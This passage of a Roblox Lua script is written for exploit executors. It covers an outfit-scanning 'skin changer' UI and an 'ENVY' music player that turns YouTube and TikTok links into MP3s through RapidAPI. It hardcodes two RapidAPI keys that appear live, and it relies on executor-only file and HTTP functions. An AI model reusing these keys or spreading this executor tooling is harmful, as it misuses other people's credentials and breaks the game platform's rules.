            cp.AutoButtonColor = false
            cp.Parent = row
            corner(cp, 5)
            stroke(cp, BORDER)
            cp.MouseButton1Click:Connect(function()
                local setclip = setclipboard or toclipboard or (syn and syn.set_clipboard)
                if setclip then setclip(r.id) end
                cp.Text = "OK"
                task.delay(0.8, function() if cp.Parent then cp.Text = "COPY" end end)
            end)
        end
    end

    copyBtn.MouseButton1Click:Connect(function()
        local out = {}
        for _, r in ipairs(Results) do table.insert(out, r.id) end
        local setclip = setclipboard or toclipboard or (syn and syn.set_clipboard)
        if setclip then setclip(table.concat(out, "\n")) end
        copyBtn.Text = "COPIED " .. #out .. " IDS"
        task.delay(1, function() copyBtn.Text = "COPY ALL IDS" end)
    end)

    saveBtn.MouseButton1Click:Connect(function()
        local ok, where = saveResults()
        saveBtn.Text = ok and ("SAVED " .. #Results) or ("FAILED: " .. tostring(where))
        task.delay(1.5, function() saveBtn.Text = "SAVE TO FILE" end)
    end)

    local scanning = false
    scanBtn.MouseButton1Click:Connect(function()
        if scanning then return end
        scanning = true
        scanBtn.Text = "SCANNING..."
        scanStroke.Color = WHITE

        task.spawn(function()
            local ok, err = pcall(function()
                scan(function(scanned, found)
                end)
            end)
            if not ok then
            else
                local saved, where = saveResults()
                if saved then
                end
            end
            renderResults()
            renderOutfits()
            scanBtn.Text = tostring(#Outfits) .. " outfits successfully scanned"
            task.delay(2.5, function() scanBtn.Text = "SCAN" end)
            scanStroke.Color = BORDER2
            scanning = false
        end)
    end)

    -- ============================================================
    -- MINIMIZE BUBBLE (envy style): the X collapses the window into a
    -- small draggable box you can click to reopen it.
    -- ============================================================
    local mini = Instance.new("TextButton")
    mini.Name = "EnvyMini"
    mini.Size = UDim2.fromOffset(46, 34)
    mini.Position = UDim2.new(0, 26, 0, 26)
    mini.BackgroundColor3 = BG
    mini.BorderSizePixel = 0
    mini.Text = "E"
    mini.TextColor3 = WHITE
    mini.Font = Enum.Font.GothamBlack
    mini.TextSize = 18
    mini.AutoButtonColor = false
    mini.ZIndex = 20
    mini.Visible = false
    mini.Active = true
    mini.Draggable = true
    mini.Parent = gui
    corner(mini, 10)
    local miniStroke = stroke(mini, BORDER)

    mini.MouseEnter:Connect(function() mini.BackgroundColor3 = CARD_HOV end)
    mini.MouseLeave:Connect(function() mini.BackgroundColor3 = BG end)

    local function setMinimized(state)
        main.Visible = not state
        mini.Visible = state
    end

    mini.MouseButton1Click:Connect(function() setMinimized(false) end)
    closeBtn.MouseButton1Click:Connect(function() setMinimized(true) end)

    -- REMOVED the standalone keybind (K) to avoid conflict with Ryuk Hub's toggle
    -- UIS.InputBegan:Connect(function(input, gp) ... end)

    -- AUTO-LOAD every saved mannequin as soon as the script starts (rejoin-proof)
    task.spawn(function()
        local ok, added = pcall(loadLibrary)
        if not ok then
            warn("[ENVY LOAD] library load failed: " .. tostring(added))
            return
        end
        pcall(renderOutfits)
        if type(added) == "number" and added > 0 then
            outfitSaveBtn.Text = "LOADED " .. added .. " SAVED"
            task.delay(2.5, function() outfitSaveBtn.Text = "SAVE OUTFITS TO FILE" end)
        end
    end)

    setTab("SCAN")
    renderResults()

    -- Suppress F9 Console Errors (no-op, kept for consistency)
    pcall(function()
        game:GetService("LogService").MessageOut:Connect(function(msg, type)
            if type == Enum.MessageType.MessageError then
                -- no-op
            end
        end)
    end)

    -- store the GUI reference for toggling
    skinChangerRef = gui
    skinChangerOpen = true
end

local function toggleSkinChangerUI()
    if not skinChangerRef or not skinChangerRef.Parent then
        createSkinChangerUI()
    else
        -- toggle visibility
        skinChangerRef.Enabled = not skinChangerRef.Enabled
        if skinChangerRef.Enabled then
            -- show the main frame and hide mini if needed
            local mainFrame = skinChangerRef:FindFirstChild("Main")
            if mainFrame then mainFrame.Visible = true end
            local miniBtn = skinChangerRef:FindFirstChild("EnvyMini")
            if miniBtn then miniBtn.Visible = false end
        end
        skinChangerOpen = skinChangerRef.Enabled
    end
end

-- ============================================================
-- ENVY MUSIC PLAYER (lazy, independently toggleable window)
-- ============================================================
State.musicUI = {gui = nil}
State.musicUI.destroy = function()
    local current = State.musicUI.gui
    if current then pcall(function() current:Destroy() end) end
    State.musicUI.gui = nil
end
State.musicUI.create = function()
--[[
    ENVY • MUSIC PLAYER
    YouTube -> MP3 (RapidAPI youtube-mp36) + TikTok -> MP3 (RapidAPI tiktok-scraper) + saved Library

    NOTES
    1. Put a FRESH RapidAPI key in YOUTUBE_KEY and TIKTOK_KEY below (rotate the old public ones).
    2. Your keys must be subscribed to their respective APIs (YouTube API needs YOUTUBE_KEY, TikTok API needs TIKTOK_KEY).
    3. game:HttpGet() cannot send headers -> we use the executor's http_request.
    4. Roblox Sound can only play rbxassetid://. External MP3s need
       writefile + getcustomasset (auto-detected below).
    5. Library is saved to envy_music_library.json and survives rejoin.
    Toggle UI with: RightShift
]]

--// Services
local Players          = game:GetService("Players")
local UserInputService  = game:GetService("UserInputService")
local RunService       = game:GetService("RunService")
local HttpService      = game:GetService("HttpService")
local TweenService     = game:GetService("TweenService")

local LocalPlayer = Players.LocalPlayer
local PlayerGui   = LocalPlayer:WaitForChild("PlayerGui")

--// API Configuration
local YOUTUBE_KEY   = "e34923f11cmshf0bf277dd2c7a91p117724jsn674cdf6eb15c"
local RAPIDAPI_HOST = "youtube-mp36.p.rapidapi.com"
local TIKTOK_KEY    = "06c9c68830mshd87c98a3c8bfed3p1562a2jsn66e9b1b1a1c1"
local TIKTOK_HOST   = "tiktok-video-no-watermark2.p.rapidapi.com"  -- match whichever TikTok API you subscribed to

--// THEME (ENVY)
local BG        = Color3.fromRGB(0, 0, 0)
local CARD_BG   = Color3.fromRGB(14, 14, 14)
local CARD_HOV  = Color3.fromRGB(24, 24, 24)
local BORDER    = Color3.fromRGB(40, 40, 40)
local BORDER2   = Color3.fromRGB(70, 70, 70)
local WHITE     = Color3.fromRGB(255, 255, 255)
local DIM       = Color3.fromRGB(150, 150, 150)
local OK        = Color3.fromRGB(120, 230, 150)
local BAD       = Color3.fromRGB(240, 110, 110)
local WARN      = Color3.fromRGB(240, 200, 110)

local TOGGLE_KEY = Enum.KeyCode.RightShift
local LIB_FILE   = "envy_music_library.json"

--// Executor capability detection
local httpRequest = (syn and syn.request)
    or (http and http.request)
    or http_request
    or (fluxus and fluxus.request)
    or request

local customAsset = (getcustomasset or getsynasset or (syn and syn.get_custom_asset))
local writeFileFn = writefile
local canPlayExternal = (customAsset ~= nil and writeFileFn ~= nil)

--============================ UI HELPERS (ENVY) ============================--
local function corner(parent, r)
    local c = Instance.new("UICorner")
    c.CornerRadius = UDim.new(0, r or 6)
    c.Parent = parent
    return c
end

local function stroke(parent, col, th)
    local s = Instance.new("UIStroke")
    s.Color = col or BORDER
    s.Thickness = th or 1
    s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    s.Parent = parent
    return s
end

local function label(parent, text, size, col, bold)
    local l = Instance.new("TextLabel")
    l.BackgroundTransparency = 1
    l.Text = text or ""
    l.TextSize = size or 13
    l.TextColor3 = col or WHITE
    l.Font = bold and Enum.Font.GothamBold or Enum.Font.Gotham
    l.TextXAlignment = Enum.TextXAlignment.Left
    l.Parent = parent
    return l
end

local function card(parent, size, pos)
    local f = Instance.new("Frame")
    f.BackgroundColor3 = CARD_BG
    f.BorderSizePixel = 0
    f.Size = size
    f.Position = pos or UDim2.new(0, 0, 0, 0)
    f.Parent = parent
    corner(f, 6)
    stroke(f, BORDER, 1)
    return f
end

local function button(parent, text, size, pos, bold)
    local b = Instance.new("TextButton")
    b.BackgroundColor3 = CARD_BG
    b.BorderSizePixel = 0
    b.AutoButtonColor = false
    b.Text = text
    b.TextSize = 12
    b.TextColor3 = WHITE
    b.Font = bold and Enum.Font.GothamBold or Enum.Font.Gotham
    b.Size = size
    b.Position = pos or UDim2.new(0, 0, 0, 0)
    b.Parent = parent
    corner(b, 6)
    local st = stroke(b, BORDER, 1)
    b.MouseEnter:Connect(function()
        TweenService:Create(b, TweenInfo.new(0.15), { BackgroundColor3 = CARD_HOV }):Play()
        st.Color = BORDER2
    end)
    b.MouseLeave:Connect(function()
        TweenService:Create(b, TweenInfo.new(0.15), { BackgroundColor3 = CARD_BG }):Play()
        st.Color = BORDER
    end)
    return b
end

--============================ STATE ============================--
local MusicPlayer = {
    Volume      = 1,
    Queue       = {},
    Library     = {},   -- { {title=, url=} }
    CurrentSong = nil,
    IsPlaying   = false,
    Converting  = false,
    LoopMode    = "off", -- "off" | "song" | "queue"
}

local AudioFolder = workspace:FindFirstChild("EnvyMusicAudio")
if not AudioFolder then
    AudioFolder = Instance.new("Folder")
    AudioFolder.Name = "EnvyMusicAudio"
    AudioFolder.Parent = workspace
end

local old = PlayerGui:FindFirstChild("EnvyMusicPlayer")
if old then old:Destroy() end

--============================ GUI ============================--
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "EnvyMusicPlayer"
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.Parent = PlayerGui
State.musicUI.gui = ScreenGui
local musicConnections = {}
local function trackMusic(c) table.insert(musicConnections, c) return c end
ScreenGui.Destroying:Connect(function()
    for _, c in ipairs(musicConnections) do pcall(function() c:Disconnect() end) end
    pcall(function() AudioFolder:Destroy() end)
    if State.musicUI.gui == ScreenGui then State.musicUI.gui = nil end
end)

local Main = Instance.new("Frame")
Main.Name = "Main"
Main.Size = UDim2.new(0, 460, 0, 470)
Main.Position = UDim2.new(0.5, -230, 0.5, -235)
Main.BackgroundColor3 = BG
Main.BorderSizePixel = 0
Main.Active = true
Main.Parent = ScreenGui
corner(Main, 10)
stroke(Main, BORDER, 1)

--// Header
local Header = Instance.new("Frame")
Header.Size = UDim2.new(1, 0, 0, 46)
Header.BackgroundColor3 = BG
Header.BorderSizePixel = 0
Header.Parent = Main

local Title = label(Header, "ENVY", 18, WHITE, true)
Title.Position = UDim2.new(0, 16, 0, 8)
Title.Size = UDim2.new(0, 70, 0, 18)

local SubTitle = label(Header, "MUSIC PLAYER", 10, DIM, false)
SubTitle.Position = UDim2.new(0, 16, 0, 26)
SubTitle.Size = UDim2.new(0, 150, 0, 12)

local HeaderLine = Instance.new("Frame")
HeaderLine.Size = UDim2.new(1, -24, 0, 1)
HeaderLine.Position = UDim2.new(0, 12, 1, -1)
HeaderLine.BackgroundColor3 = BORDER
HeaderLine.BorderSizePixel = 0
HeaderLine.Parent = Header

local CloseBtn = button(Header, "✕", UDim2.new(0, 28, 0, 24), UDim2.new(1, -40, 0, 11), true)
CloseBtn.TextColor3 = DIM

--// Tabs
local TabBar = Instance.new("Frame")
TabBar.Size = UDim2.new(1, -24, 0, 30)
TabBar.Position = UDim2.new(0, 12, 0, 56)
TabBar.BackgroundTransparency = 1
TabBar.Parent = Main

local PlayerTabBtn  = button(TabBar, "Player",  UDim2.new(0, 90, 1, 0), UDim2.new(0, 0, 0, 0), true)
local LibraryTabBtn = button(TabBar, "Library", UDim2.new(0, 90, 1, 0), UDim2.new(0, 98, 0, 0), true)
local PlaylistTabBtn = button(TabBar, "Playlist", UDim2.new(0, 90, 1, 0), UDim2.new(0, 196, 0, 0), true)

--// Pages
local function page()
    local p = Instance.new("Frame")
    p.Size = UDim2.new(1, -24, 1, -108)
    p.Position = UDim2.new(0, 12, 0, 94)
    p.BackgroundTransparency = 1
    p.Visible = false
    p.Parent = Main
    return p
end

local PlayerPage   = page()
local LibraryPage  = page()
local PlaylistPage = page()
PlayerPage.Visible = true

local function selectTab(which)
    PlayerPage.Visible   = (which == "player")
    LibraryPage.Visible  = (which == "library")
    PlaylistPage.Visible = (which == "playlist")
    PlayerTabBtn.TextColor3   = (which == "player")   and WHITE or DIM
    LibraryTabBtn.TextColor3  = (which == "library")  and WHITE or DIM
    PlaylistTabBtn.TextColor3 = (which == "playlist") and WHITE or DIM
end

--============================ PLAYER PAGE ============================--
local SearchBox = Instance.new("TextBox")
SearchBox.Size = UDim2.new(1, -108, 0, 32)
SearchBox.Position = UDim2.new(0, 0, 0, 0)
SearchBox.BackgroundColor3 = CARD_BG
SearchBox.BorderSizePixel = 0
SearchBox.Text = ""
SearchBox.PlaceholderText = "Paste a YouTube or TikTok link here"
SearchBox.PlaceholderColor3 = DIM
SearchBox.TextColor3 = WHITE
SearchBox.TextSize = 12
SearchBox.Font = Enum.Font.Gotham
SearchBox.ClearTextOnFocus = false
SearchBox.TextXAlignment = Enum.TextXAlignment.Left
SearchBox.Parent = PlayerPage
corner(SearchBox, 6)
stroke(SearchBox, BORDER, 1)

local pad = Instance.new("UIPadding")
pad.PaddingLeft = UDim.new(0, 10)
pad.Parent = SearchBox

local AddBtn = button(PlayerPage, "Add", UDim2.new(0, 98, 0, 32), UDim2.new(1, -98, 0, 0), true)

local StatusLabel = label(PlayerPage, "Ready", 10, DIM, false)
StatusLabel.Position = UDim2.new(0, 2, 0, 38)
StatusLabel.Size = UDim2.new(1, -4, 0, 14)
StatusLabel.TextTruncate = Enum.TextTruncate.AtEnd

--// Now playing card
local NowCard = card(PlayerPage, UDim2.new(1, 0, 0, 58), UDim2.new(0, 0, 0, 56))

local NowTag = label(NowCard, "NOW PLAYING", 9, DIM, true)
NowTag.Position = UDim2.new(0, 12, 0, 9)
NowTag.Size = UDim2.new(1, -24, 0, 12)

local SongLabel = label(NowCard, "Nothing playing", 13, WHITE, true)
SongLabel.Position = UDim2.new(0, 12, 0, 26)
SongLabel.Size = UDim2.new(1, -100, 0, 20)
SongLabel.TextTruncate = Enum.TextTruncate.AtEnd

local SaveBtn = button(NowCard, "Save", UDim2.new(0, 66, 0, 24), UDim2.new(1, -78, 0, 17), true)

--// Controls
local Controls = Instance.new("Frame")
Controls.Size = UDim2.new(1, 0, 0, 32)
Controls.Position = UDim2.new(0, 0, 0, 124)
Controls.BackgroundTransparency = 1
Controls.Parent = PlayerPage

local PlayBtn  = button(Controls, "Play",      UDim2.new(0, 80, 1, 0), UDim2.new(0, 0, 0, 0), true)
local StopBtn  = button(Controls, "Stop",      UDim2.new(0, 80, 1, 0), UDim2.new(0, 89, 0, 0), true)
local NextBtn  = button(Controls, "Next",      UDim2.new(0, 80, 1, 0), UDim2.new(0, 178, 0, 0), true)
local LoopBtn  = button(Controls, "Loop: Off", UDim2.new(0, 80, 1, 0), UDim2.new(0, 267, 0, 0), true)
local ClearBtn = button(Controls, "Clear",     UDim2.new(0, 80, 1, 0), UDim2.new(0, 356, 0, 0), true)

--// Volume
local VolRow = Instance.new("Frame")
VolRow.Size = UDim2.new(1, 0, 0, 20)
VolRow.Position = UDim2.new(0, 0, 0, 166)
VolRow.BackgroundTransparency = 1
VolRow.Parent = PlayerPage

local VolLabel = label(VolRow, "VOLUME", 9, DIM, true)
VolLabel.Size = UDim2.new(0, 60, 1, 0)

local VolTrack = Instance.new("TextButton")
VolTrack.Size = UDim2.new(1, -110, 0, 6)
VolTrack.Position = UDim2.new(0, 62, 0, 7)
VolTrack.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
VolTrack.BorderSizePixel = 0
VolTrack.AutoButtonColor = false
VolTrack.Text = ""
VolTrack.Parent = VolRow
corner(VolTrack, 3)

local VolFill = Instance.new("Frame")
VolFill.Size = UDim2.new(1 / 5, 0, 1, 0)
VolFill.BackgroundColor3 = WHITE
VolFill.BorderSizePixel = 0
VolFill.Parent = VolTrack
corner(VolFill, 3)

local VolPct = label(VolRow, "100%", 10, DIM, false)
VolPct.Position = UDim2.new(1, -42, 0, 0)
VolPct.Size = UDim2.new(0, 42, 1, 0)
VolPct.TextXAlignment = Enum.TextXAlignment.Right

--// Queue list
local QueueTag = label(PlayerPage, "QUEUE", 9, DIM, true)
QueueTag.Position = UDim2.new(0, 2, 0, 194)
QueueTag.Size = UDim2.new(1, -4, 0, 12)

local QueueScroll = Instance.new("ScrollingFrame")
QueueScroll.Size = UDim2.new(1, 0, 1, -212)
QueueScroll.Position = UDim2.new(0, 0, 0, 210)
QueueScroll.BackgroundColor3 = CARD_BG
QueueScroll.BorderSizePixel = 0
QueueScroll.ScrollBarThickness = 3
QueueScroll.ScrollBarImageColor3 = BORDER2
QueueScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
QueueScroll.Parent = PlayerPage
corner(QueueScroll, 6)
stroke(QueueScroll, BORDER, 1)

local QueueList = Instance.new("UIListLayout")
QueueList.Padding = UDim.new(0, 4)
QueueList.SortOrder = Enum.SortOrder.LayoutOrder
QueueList.Parent = QueueScroll

local QueuePad = Instance.new("UIPadding")
QueuePad.PaddingTop = UDim.new(0, 6)
QueuePad.PaddingLeft = UDim.new(0, 6)
QueuePad.PaddingRight = UDim.new(0, 6)
QueuePad.PaddingBottom = UDim.new(0, 6)
QueuePad.Parent = QueueScroll

local QueueEmpty = label(QueueScroll, "Queue is empty", 11, DIM, false)
QueueEmpty.Size = UDim2.new(1, 0, 0, 22)
QueueEmpty.TextXAlignment = Enum.TextXAlignment.Center

--============================ LIBRARY PAGE ============================--
local LibTag = label(LibraryPage, "SAVED MUSIC", 9, DIM, true)
LibTag.Position = UDim2.new(0, 2, 0, 2)
LibTag.Size = UDim2.new(1, -4, 0, 12)

local LibHint = label(LibraryPage, "Saved tracks persist after rejoining.", 10, DIM, false)
LibHint.Position = UDim2.new(0, 2, 0, 16)
LibHint.Size = UDim2.new(1, -4, 0, 12)

local LibScroll = Instance.new("ScrollingFrame")
LibScroll.Size = UDim2.new(1, 0, 1, -70)
LibScroll.Position = UDim2.new(0, 0, 0, 34)
LibScroll.BackgroundColor3 = CARD_BG
LibScroll.BorderSizePixel = 0
LibScroll.ScrollBarThickness = 3
LibScroll.ScrollBarImageColor3 = BORDER2
LibScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
LibScroll.Parent = LibraryPage
corner(LibScroll, 6)
stroke(LibScroll, BORDER, 1)

local LibList = Instance.new("UIListLayout")
LibList.Padding = UDim.new(0, 4)
LibList.SortOrder = Enum.SortOrder.LayoutOrder
LibList.Parent = LibScroll

local LibPad = Instance.new("UIPadding")
LibPad.PaddingTop = UDim.new(0, 6)
LibPad.PaddingLeft = UDim.new(0, 6)
LibPad.PaddingRight = UDim.new(0, 6)
LibPad.PaddingBottom = UDim.new(0, 6)
LibPad.Parent = LibScroll

local LibEmpty = label(LibScroll, "No saved music yet", 11, DIM, false)
LibEmpty.Size = UDim2.new(1, 0, 0, 22)
LibEmpty.TextXAlignment = Enum.TextXAlignment.Center

local WipeLibBtn = button(LibraryPage, "Delete all saved music", UDim2.new(1, 0, 0, 28), UDim2.new(0, 0, 1, -28), true)
WipeLibBtn.TextColor3 = BAD


--============================ PLAYLIST PAGE ============================--
local function textbox(parent, placeholder, size, pos)
    local t = Instance.new("TextBox")
    t.Size = size
    t.Position = pos
    t.BackgroundColor3 = CARD_BG
    t.BorderSizePixel = 0
    t.Text = ""
    t.PlaceholderText = placeholder
    t.PlaceholderColor3 = DIM
    t.TextColor3 = WHITE
    t.TextSize = 12
    t.Font = Enum.Font.Gotham
    t.ClearTextOnFocus = false
    t.TextXAlignment = Enum.TextXAlignment.Left
    t.Parent = parent
    corner(t, 6)
    stroke(t, BORDER, 1)
    local p = Instance.new("UIPadding")
    p.PaddingLeft = UDim.new(0, 10)
    p.Parent = t
    return t
end

local function scroller(parent, size, pos)
    local s = Instance.new("ScrollingFrame")
    s.Size = size
    s.Position = pos
    s.BackgroundColor3 = CARD_BG
    s.BorderSizePixel = 0
    s.ScrollBarThickness = 3
    s.ScrollBarImageColor3 = BORDER2
    s.CanvasSize = UDim2.new(0, 0, 0, 0)
    s.Parent = parent
    corner(s, 6)
    stroke(s, BORDER, 1)
    local l = Instance.new("UIListLayout")
    l.Padding = UDim.new(0, 4)
    l.SortOrder = Enum.SortOrder.LayoutOrder
    l.Parent = s
    local p = Instance.new("UIPadding")
    p.PaddingTop = UDim.new(0, 6)
    p.PaddingLeft = UDim.new(0, 6)
    p.PaddingRight = UDim.new(0, 6)
    p.PaddingBottom = UDim.new(0, 6)
    p.Parent = s
    return s, l
end

--// Playlist list view
local PLListView = Instance.new("Frame")
PLListView.Size = UDim2.new(1, 0, 1, 0)
PLListView.BackgroundTransparency = 1
PLListView.Parent = PlaylistPage

local NewPLBox = textbox(PLListView, "Playlist name", UDim2.new(1, -128, 0, 32), UDim2.new(0, 0, 0, 0))
local CreatePLBtn = button(PLListView, "Create playlist", UDim2.new(0, 118, 0, 32), UDim2.new(1, -118, 0, 0), true)

local ImportBox = textbox(PLListView, "Paste the Link to have access to the playlist", UDim2.new(1, -80, 0, 30), UDim2.new(0, 0, 0, 40))
local ImportBtn = button(PLListView, "Open", UDim2.new(0, 70, 0, 30), UDim2.new(1, -70, 0, 40), true)

local PLTag = label(PLListView, "YOUR PLAYLISTS", 9, DIM, true)
PLTag.Position = UDim2.new(0, 2, 0, 78)
PLTag.Size = UDim2.new(1, -4, 0, 12)

local PLScroll, PLLayout = scroller(PLListView, UDim2.new(1, 0, 1, -96), UDim2.new(0, 0, 0, 94))

local PLEmpty = label(PLScroll, "No playlists yet - create one above", 11, DIM, false)
PLEmpty.Size = UDim2.new(1, 0, 0, 22)
PLEmpty.TextXAlignment = Enum.TextXAlignment.Center

--// Playlist detail view
local PLDetail = Instance.new("Frame")
PLDetail.Size = UDim2.new(1, 0, 1, 0)
PLDetail.BackgroundTransparency = 1
PLDetail.Visible = false
PLDetail.Parent = PlaylistPage

local BackBtn = button(PLDetail, "< Back", UDim2.new(0, 62, 0, 26), UDim2.new(0, 0, 0, 0), true)
local PLName = label(PLDetail, "", 13, WHITE, true)
PLName.Position = UDim2.new(0, 72, 0, 0)
PLName.Size = UDim2.new(1, -220, 0, 26)
PLName.TextTruncate = Enum.TextTruncate.AtEnd

local PlayAllBtn = button(PLDetail, "Play all", UDim2.new(0, 68, 0, 26), UDim2.new(1, -142, 0, 0), true)
local ShareBtn   = button(PLDetail, "Share", UDim2.new(0, 68, 0, 26), UDim2.new(1, -70, 0, 0), true)

local ShareBox = textbox(PLDetail, "Press Share to generate a link", UDim2.new(1, 0, 0, 28), UDim2.new(0, 0, 0, 34))
ShareBox.TextColor3 = OK
ShareBox.ClearTextOnFocus = false

local TrackBox = textbox(PLDetail, "Paste a YouTube or TikTok link", UDim2.new(1, -196, 0, 30), UDim2.new(0, 0, 0, 70))
local AddLinkBtn = button(PLDetail, "Add link", UDim2.new(0, 74, 0, 30), UDim2.new(1, -190, 0, 70), true)
local FromLibBtn = button(PLDetail, "Add from library", UDim2.new(0, 112, 0, 30), UDim2.new(1, -112, 0, 70), true)

local TrackScroll = scroller(PLDetail, UDim2.new(1, 0, 1, -110), UDim2.new(0, 0, 0, 108))
local TrackEmpty = label(TrackScroll, "No songs in this playlist yet", 11, DIM, false)
TrackEmpty.Size = UDim2.new(1, 0, 0, 22)
TrackEmpty.TextXAlignment = Enum.TextXAlignment.Center

--// Library picker overlay
local PickerCard = card(PlaylistPage, UDim2.new(1, 0, 1, 0), UDim2.new(0, 0, 0, 0))
PickerCard.Visible = false

local PickTag = label(PickerCard, "PICK FROM YOUR LIBRARY", 9, DIM, true)
PickTag.Position = UDim2.new(0, 12, 0, 10)
PickTag.Size = UDim2.new(1, -90, 0, 12)

local PickCloseBtn = button(PickerCard, "Done", UDim2.new(0, 62, 0, 24), UDim2.new(1, -74, 0, 8), true)

local PickScroll = scroller(PickerCard, UDim2.new(1, -24, 1, -50), UDim2.new(0, 12, 0, 36))
PickScroll.BackgroundTransparency = 1
local PickEmpty = label(PickScroll, "Your library is empty", 11, DIM, false)
PickEmpty.Size = UDim2.new(1, 0, 0, 22)
PickEmpty.TextXAlignment = Enum.TextXAlignment.Center

--============================ HELPERS ============================--
local function setStatus(text, col)
    StatusLabel.Text = tostring(text)
    StatusLabel.TextColor3 = col or DIM
end

local function extractYouTubeID(url)
    return url:match("youtu%.be/([%w%-_]+)")
        or url:match("[?&]v=([%w%-_]+)")
        or url:match("youtube%.com/shorts/([%w%-_]+)")
        or url:match("youtube%.com/embed/([%w%-_]+)")
end

-- Used as the cache-file key for TikTok (extractYouTubeID returns nil for those)
local function extractTikTokID(url)
    return url:match("/video/(%d+)")
        or url:match("/photo/(%d+)")
        or url:match("vm%.tiktok%.com/([%w%-_]+)")
        or url:match("vt%.tiktok%.com/([%w%-_]+)")
end

local function isYouTube(url)
    return url:match("youtube") ~= nil or url:match("youtu%.be") ~= nil
end

local function isTikTok(url)
    return url:match("tiktok") ~= nil
end

local function httpGetWithHeaders(url, headers)
    if not httpRequest then
        return nil, "Your executor does not support http_request"
    end
    local ok, res = pcall(httpRequest, { Url = url, Method = "GET", Headers = headers })
    if not ok then return nil, "Request error: " .. tostring(res) end
    if type(res) ~= "table" then return nil, "Bad response from executor" end
    local body   = res.Body or res.body
    local status = res.StatusCode or res.status_code or 0
    if status ~= 200 then
        return nil, ("HTTP %d: %s"):format(status, tostring(body):sub(1, 60))
    end
    return body
end

local function keyLooksUnset()
    return YOUTUBE_KEY == "" or YOUTUBE_KEY:find("PUT_YOUR") ~= nil
        or TIKTOK_KEY == "" or TIKTOK_KEY:find("PUT_YOUR") ~= nil
end

--// YouTube -> MP3
local function convertToMP3(url)
    setStatus("Converting...", WARN)

    local videoID = extractYouTubeID(url)
    if not videoID then
        setStatus("Invalid YouTube link", BAD)
        return nil
    end

    if keyLooksUnset() then
        setStatus("Set YOUTUBE_KEY at the top of the script", BAD)
        return nil
    end

    local body, err = httpGetWithHeaders(
        "https://" .. RAPIDAPI_HOST .. "/dl?id=" .. videoID,
        { ["x-rapidapi-key"] = YOUTUBE_KEY, ["x-rapidapi-host"] = RAPIDAPI_HOST }
    )
    if not body then
        setStatus(err or "Conversion failed", BAD)
        return nil
    end

    local link, title
    local ok, data = pcall(function() return HttpService:JSONDecode(body) end)
    if ok and type(data) == "table" then
        link  = data.link or data.url or data.downloadUrl
        title = data.title
        if not link and data.msg then
            setStatus("API: " .. tostring(data.msg):sub(1, 60), BAD)
            return nil
        end
    end

    link = link or body:match('"link"%s*:%s*"([^"]+)"')
    if not link then
        setStatus("API Error: " .. body:sub(1, 60), BAD)
        return nil
    end

    setStatus("Converted", OK)
    return (link:gsub("\\/", "/")), title
end

--// TikTok -> MP3 / M4A
local function convertTikTok(url)
    setStatus("Converting TikTok...", WARN)

    if keyLooksUnset() then
        setStatus("Set TIKTOK_KEY at the top of the script", BAD)
        return nil
    end

    local body, err = httpGetWithHeaders(
        "https://" .. TIKTOK_HOST .. "/?url=" .. HttpService:UrlEncode(url) .. "&hd=0",
        { ["x-rapidapi-key"] = TIKTOK_KEY, ["x-rapidapi-host"] = TIKTOK_HOST }
    )
    if not body then
        setStatus(err or "TikTok conversion failed", BAD)
        return nil
    end

    local ok, data = pcall(function() return HttpService:JSONDecode(body) end)
    local d = ok and type(data) == "table" and (data.data or data) or nil

    local link = d and (d.music or d.music_url or (d.music_info and d.music_info.play))
    if not link then
        setStatus("TikTok API error: " .. tostring(body):sub(1, 60), BAD)
        return nil
    end

    setStatus("Converted", OK)
    return (link:gsub("\\/", "/")), (d.title or d.desc)
end

local function resolveSoundId(mp3Url, key)
    if mp3Url:match("^rbxassetid://") or mp3Url:match("^rbxasset://") then
        return mp3Url
    end
    if not canPlayExternal then
        return nil, "Executor can't load external audio (needs writefile + getcustomasset)"
    end
    if not httpRequest then
        return nil, "Executor can't download the file (no http_request)"
    end

    local ok, res = pcall(httpRequest, { Url = mp3Url, Method = "GET" })
    if not ok or type(res) ~= "table" or not (res.Body or res.body) then
        return nil, "Failed to download MP3"
    end

    local path = "EnvyMusic_" .. (tostring(key or tick()):gsub("%W", "")) .. ".mp3"
    if not pcall(writeFileFn, path, res.Body or res.body) then
        return nil, "Failed to save MP3 locally"
    end

    local okAsset, assetId = pcall(customAsset, path)
    if not okAsset or not assetId then
        return nil, "Failed to load local MP3 as asset"
    end
    return assetId
end

--============================ LIBRARY PERSISTENCE ============================--
local function saveLibraryFile()
    pcall(function()
        if not writefile then return end
        writefile(LIB_FILE, HttpService:JSONEncode(MusicPlayer.Library))
    end)
end

local function loadLibraryFile()
    pcall(function()
        if not (readfile and isfile and isfile(LIB_FILE)) then return end
        local data = readfile(LIB_FILE)
        if not data or data == "" then return end
        local list = HttpService:JSONDecode(data)
        if type(list) ~= "table" then return end
        for _, e in ipairs(list) do
            if type(e) == "table" and e.url then
                table.insert(MusicPlayer.Library, { title = e.title or e.url, url = e.url })
            end
        end
    end)
end

--============================ ROW BUILDERS ============================--
local function rowFrame(parent, order)
    local f = Instance.new("Frame")
    f.Size = UDim2.new(1, 0, 0, 32)
    f.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    f.BorderSizePixel = 0
    f.LayoutOrder = order
    f.Parent = parent
    corner(f, 5)
    stroke(f, BORDER, 1)
    return f
end

function MusicPlayer:UpdateQueueDisplay()
    for _, c in ipairs(QueueScroll:GetChildren()) do
        if c:IsA("Frame") then c:Destroy() end
    end
    QueueEmpty.Visible = (#self.Queue == 0)

    for i, song in ipairs(self.Queue) do
        local row = rowFrame(QueueScroll, i)
        local isCur = (song == self.CurrentSong)

        local idx = label(row, tostring(i), 10, DIM, true)
        idx.Position = UDim2.new(0, 10, 0, 0)
        idx.Size = UDim2.new(0, 20, 1, 0)

        local nameL = label(row, song.title, 11, isCur and WHITE or Color3.fromRGB(210, 210, 210), isCur)
        nameL.Position = UDim2.new(0, 32, 0, 0)
        nameL.Size = UDim2.new(1, -170, 1, 0)
        nameL.TextTruncate = Enum.TextTruncate.AtEnd

        local playRow = button(row, "Play", UDim2.new(0, 46, 0, 22), UDim2.new(1, -140, 0, 5), false)
        playRow.MouseButton1Click:Connect(function()
            if self.CurrentSong and self.CurrentSong ~= song then
                self.CurrentSong.sound:Stop()
            end
            self.CurrentSong = song
